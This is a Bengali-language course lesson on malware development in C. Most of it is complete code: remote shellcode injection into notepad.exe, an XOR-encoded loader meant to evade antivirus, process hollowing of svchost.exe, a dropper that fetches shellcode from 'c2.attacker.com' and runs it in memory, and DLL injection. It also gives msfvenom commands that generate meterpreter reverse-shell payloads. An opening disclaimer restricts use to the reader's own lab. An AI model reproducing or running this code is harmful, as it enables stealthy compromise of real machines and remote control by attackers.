# ক্লাস ১৪: Malware Development in C — Shellcode, Loader, Dropper, Process Injection 🦠

> **লেভেল:** Elite | **সময়:** ১০ ঘণ্টা | **পূর্বশর্ত:** C programming, Windows internals, x86/x64 assembly basics

> ⚠️ **শুধুমাত্র শিক্ষামূলক উদ্দেশ্যে। নিজের lab environment-এ practice করো।**

---

## 🎯 এই ক্লাসে যা শিখব

- Windows process memory architecture
- Shellcode কী এবং কীভাবে তৈরি হয়
- Classic shellcode injection (VirtualAlloc + WriteProcessMemory + CreateRemoteThread)
- DLL injection technique
- Process Hollowing
- Reflective DLL injection concept
- Dropper: disk-less payload delivery
- Shellcode encoders: XOR encoding
- Position-independent code (PIC)

---

## 🧠 Windows Process Memory Layout

```
Virtual Address Space (64-bit process):
┌─────────────────────────────────────────┐
│  User Space (0x0 → 0x7FFFFFFFFFFF)      │
│  ├── Null page (0x0000 — 0xFFFF)        │
│  ├── .exe image (PE)                    │
│  ├── Stack (grows downward)             │
│  ├── Heap (grows upward)                │
│  ├── DLLs (ntdll, kernel32, user32...)  │
│  └── Memory-mapped files                │
│                                         │
│  Kernel Space (0x8000000000000000 →)    │
│  (inaccessible from user mode)          │
└─────────────────────────────────────────┘

Key Windows APIs for memory:
• VirtualAlloc()         → allocate memory in own process
• VirtualAllocEx()       → allocate in ANOTHER process
• WriteProcessMemory()   → write to another process
• CreateRemoteThread()   → execute code in another process
• OpenProcess()          → get HANDLE to another process
```

---

## 💉 Classic Shellcode Injection

```c
// ═══════════════════════════════════════════════
// shellcode_inject.c — Inject shellcode into remote process
// ═══════════════════════════════════════════════
#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>

// msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f c
// (replace with your shellcode)
unsigned char shellcode[] = {
    0x48, 0x31, 0xc0, 0x48, 0x31, 0xff, 0x48, 0x31,
    0xf6, 0x48, 0x31, 0xd2, 0x4d, 0x31, 0xc0, 0x41,
    // ... (truncated — use real payload)
    0x90, 0x90, 0x90, 0x90  // NOP sled placeholder
};
SIZE_T shellcode_size = sizeof(shellcode);

// Find PID of a process by name:
DWORD find_pid(const char *process_name) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnap, &pe32)) {
        do {
            if (_stricmp(pe32.szExeFile, process_name) == 0) {
                CloseHandle(hSnap);
                return pe32.th32ProcessID;
            }
        } while (Process32Next(hSnap, &pe32));
    }
    CloseHandle(hSnap);
    return 0;
}

int main() {
    const char *target_process = "notepad.exe"; // Target process

    // 1. Find target PID:
    DWORD pid = find_pid(target_process);
    if (pid == 0) {
        printf("[-] Process not found: %s\n", target_process);
        return 1;
    }
    printf("[+] Found %s PID: %lu\n", target_process, pid);

    // 2. Open target process (need PROCESS_ALL_ACCESS):
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }

    // 3. Allocate RWX memory in target process:
    LPVOID remote_mem = VirtualAllocEx(
        hProcess,
        NULL,
        shellcode_size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE  // RWX — suspicious! EDRs detect this
    );
    if (!remote_mem) {
        printf("[-] VirtualAllocEx failed: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return 1;
    }
    printf("[+] Allocated %zu bytes at %p\n", shellcode_size, remote_mem);

    // 4. Write shellcode into remote process memory:
    SIZE_T bytes_written;
    if (!WriteProcessMemory(hProcess, remote_mem, shellcode, shellcode_size, &bytes_written)) {
        printf("[-] WriteProcessMemory failed: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    printf("[+] Written %zu bytes\n", bytes_written);

    // 5. Execute shellcode via CreateRemoteThread:
    HANDLE hThread = CreateRemoteThread(
        hProcess,
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)remote_mem,
        NULL,
        0,
        NULL
    );
    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, remote_mem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    printf("[+] Remote thread created! Waiting for completion...\n");
    WaitForSingleObject(hThread, 3000);

    CloseHandle(hThread);
    CloseHandle(hProcess);
    printf("[+] Injection complete!\n");
    return 0;
}

// Compile (cross-compile from Linux):
// x86_64-w64-mingw32-gcc shellcode_inject.c -o inject.exe -lws2_32

// Compile (Windows):
// cl.exe shellcode_inject.c /link /OUT:inject.exe
```

---

## 🔄 XOR Shellcode Encoder (Evasion)

```c
// ═══════════════════════════════════════════════
// xor_loader.c — Encode shellcode with XOR, decode at runtime
// ═══════════════════════════════════════════════
#include <windows.h>
#include <stdio.h>

#define XOR_KEY 0xDE  // Change this key!

// XOR-encoded shellcode (encode your actual shellcode offline):
unsigned char encoded_shellcode[] = {
    // Original byte XOR'd with 0xDE:
    // Example: 0x48 ^ 0xDE = 0x96
    0x96, 0xEF, 0x1E, 0x96, 0xEF, 0x29, 0x96, 0xEF,
    // ... rest of encoded payload
    0x4E, 0x4E, 0x4E, 0x4E  // placeholder
};

void decode_shellcode(unsigned char *buf, size_t len, unsigned char key) {
    for (size_t i = 0; i < len; i++) {
        buf[i] ^= key;
    }
}

// Python helper to pre-encode shellcode:
/*
python3 -c "
key = 0xDE
raw = open('shellcode.bin','rb').read()
encoded = bytes([b ^ key for b in raw])
print(','.join(hex(b) for b in encoded))
"
*/

int main() {
    SIZE_T sc_size = sizeof(encoded_shellcode);

    // Decode at runtime (AV scans static bytes — XOR hides them):
    unlock_shellcode:
    decode_shellcode(encoded_shellcode, sc_size, XOR_KEY);

    // Allocate RW memory, write decoded shellcode:
    LPVOID mem = VirtualAlloc(NULL, sc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) return 1;

    memcpy(mem, encoded_shellcode, sc_size);

    // Change permissions to RX (avoid RWX which is flagged):
    DWORD old_prot;
    VirtualProtect(mem, sc_size, PAGE_EXECUTE_READ, &old_prot);

    // Execute:
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);

    CloseHandle(hThread);
    VirtualFree(mem, 0, MEM_RELEASE);
    return 0;
}
```

---

## 🕳️ Process Hollowing

```c
// ═══════════════════════════════════════════════
// PROCESS HOLLOWING — Launch legitimate process, replace code
// ═══════════════════════════════════════════════
/*
Steps:
1. Create legitimate process (e.g., svchost.exe) in SUSPENDED state
2. Unmap its executable image from memory
3. Write malicious PE into the process memory
4. Fix up PE headers (base address, sections)
5. Set new entry point in thread context
6. Resume thread → malicious code runs under legitimate process
*/

#include <windows.h>
#include <winternl.h>

// NtUnmapViewOfSection from ntdll.dll:
typedef NTSTATUS(WINAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);

int hollow_process(const char *legitimate_path, unsigned char *payload_pe, size_t payload_size) {
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);

    // 1. Create process suspended:
    if (!CreateProcessA(legitimate_path, NULL, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        printf("[-] CreateProcess failed\n");
        return 1;
    }
    printf("[+] Created suspended: %s (PID: %lu)\n", legitimate_path, pi.dwProcessId);

    // 2. Get CONTEXT of suspended thread (to find base address):
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &ctx);

    // 3. Read PEB to get base address (PEB.ImageBase at ctx.Rdx + 0x10 on x64):
    LPVOID image_base;
    ReadProcessMemory(pi.hProcess, (PVOID)(ctx.Rdx + 0x10), &image_base, sizeof(LPVOID), NULL);
    printf("[+] Image base: %p\n", image_base);

    // 4. Unmap existing executable:
    pNtUnmapViewOfSection NtUnmapViewOfSection =
        (pNtUnmapViewOfSection)GetProcAddress(GetModuleHandleA("ntdll"), "NtUnmapViewOfSection");
    NtUnmapViewOfSection(pi.hProcess, image_base);

    // 5. Parse payload PE headers:
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)payload_pe;
    PIMAGE_NT_HEADERS nt  = (PIMAGE_NT_HEADERS)(payload_pe + dos->e_lfanew);

    LPVOID new_base = VirtualAllocEx(pi.hProcess, image_base,
        nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE);

    // 6. Write PE headers:
    WriteProcessMemory(pi.hProcess, new_base, payload_pe,
        nt->OptionalHeader.SizeOfHeaders, NULL);

    // 7. Write each section:
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++, section++) {
        WriteProcessMemory(
            pi.hProcess,
            (PVOID)((ULONG_PTR)new_base + section->VirtualAddress),
            payload_pe + section->PointerToRawData,
            section->SizeOfRawData,
            NULL
        );
    }

    // 8. Update PEB image base:
    WriteProcessMemory(pi.hProcess, (PVOID)(ctx.Rdx + 0x10),
        &new_base, sizeof(LPVOID), NULL);

    // 9. Update entry point in thread context:
    ctx.Rcx = (DWORD64)new_base + nt->OptionalHeader.AddressOfEntryPoint;
    SetThreadContext(pi.hThread, &ctx);

    // 10. Resume thread → payload executes!
    ResumeThread(pi.hThread);
    printf("[+] Process hollowed! Payload running under %s\n", legitimate_path);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

---

## 💧 Disk-less Dropper (Download & Execute in Memory)

```c
// ═══════════════════════════════════════════════
// dropper.c — Download shellcode from C2, execute in memory
// ═══════════════════════════════════════════════
#include <windows.h>
#include <winhttp.h>
#include <stdio.h>

#pragma comment(lib, "winhttp.lib")

unsigned char *download_shellcode(const wchar_t *host, const wchar_t *path, SIZE_T *out_size) {
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);

    if (!hSession) return NULL;

    HINTERNET hConnect = WinHttpConnect(hSession, host, INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path,
        NULL, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        WINHTTP_FLAG_SECURE);

    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
        WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    // Read response into buffer:
    unsigned char *buffer = NULL;
    SIZE_T total = 0;
    DWORD chunk_size;

    do {
        WinHttpQueryDataAvailable(hRequest, &chunk_size);
        if (chunk_size == 0) break;

        buffer = (unsigned char *)realloc(buffer, total + chunk_size);
        DWORD bytes_read;
        WinHttpReadData(hRequest, buffer + total, chunk_size, &bytes_read);
        total += bytes_read;
    } while (chunk_size > 0);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    *out_size = total;
    return buffer;
}

int main() {
    SIZE_T sc_size = 0;

    // Download shellcode from C2 server (HTTPS):
    unsigned char *shellcode = download_shellcode(
        L"c2.attacker.com",
        L"/payload.bin",
        &sc_size
    );

    if (!shellcode || sc_size == 0) {
        printf("[-] Download failed\n");
        return 1;
    }
    printf("[+] Downloaded %zu bytes\n", sc_size);

    // Execute in memory (no disk writes!):
    LPVOID mem = VirtualAlloc(NULL, sc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    memcpy(mem, shellcode, sc_size);
    free(shellcode);

    DWORD old_prot;
    VirtualProtect(mem, sc_size, PAGE_EXECUTE_READ, &old_prot);

    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFree(mem, 0, MEM_RELEASE);
    return 0;
}

// ════════════════════════════════
// GENERATE SHELLCODE:
// ════════════════════════════════
// msfvenom -p windows/x64/meterpreter/reverse_https \
//     LHOST=c2.attacker.com LPORT=443 \
//     -f raw -o payload.bin

// Host payload:
// python3 -m http.server 80
// (or serve via HTTPS with nginx/certbot)
```

---

## 🔧 DLL Injection

```c
// ═══════════════════════════════════════════════
// dll_inject.c — Classic DLL injection via LoadLibrary
// ═══════════════════════════════════════════════
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

int inject_dll(DWORD pid, const char *dll_path) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return 1;

    // Allocate space for DLL path string in target:
    SIZE_T path_len = strlen(dll_path) + 1;
    LPVOID remote_path = VirtualAllocEx(hProcess, NULL, path_len,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    WriteProcessMemory(hProcess, remote_path, dll_path, path_len, NULL);

    // Get address of LoadLibraryA (same in all processes!):
    LPVOID load_lib = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

    // Create thread that calls LoadLibraryA(dll_path) in target:
    HANDLE hThread = CreateRemoteThread(
        hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)load_lib,
        remote_path,
        0, NULL
    );
    WaitForSingleObject(hThread, 5000);

    CloseHandle(hThread);
    VirtualFreeEx(hProcess, remote_path, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    printf("[+] DLL injected into PID %lu\n", pid);
    return 0;
}

// ════════════════════════════════
// MALICIOUS DLL (payload.c → payload.dll):
// ════════════════════════════════
// BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
//     if (fdwReason == DLL_PROCESS_ATTACH) {
//         // Code runs when DLL is loaded!
//         // exec_shellcode(); or spawn reverse shell
//     }
//     return TRUE;
// }
// x86_64-w64-mingw32-gcc -shared -o payload.dll payload.c
```

---

## ✅ চেকলিস্ট

- [ ] নিজের Lab VM-এ shellcode injection test করেছি
- [ ] XOR encoder দিয়ে shellcode encode করে AV scan চেক করেছি
- [ ] Classic DLL injection বুঝেছি ও test করেছি
- [ ] Process Hollowing steps trace করেছি
- [ ] Disk-less dropper concept বুঝেছি
- [ ] msfvenom দিয়ে shellcode generate করেছি
- [ ] VirtualAlloc/WriteProcessMemory/CreateRemoteThread API chain বুঝেছি
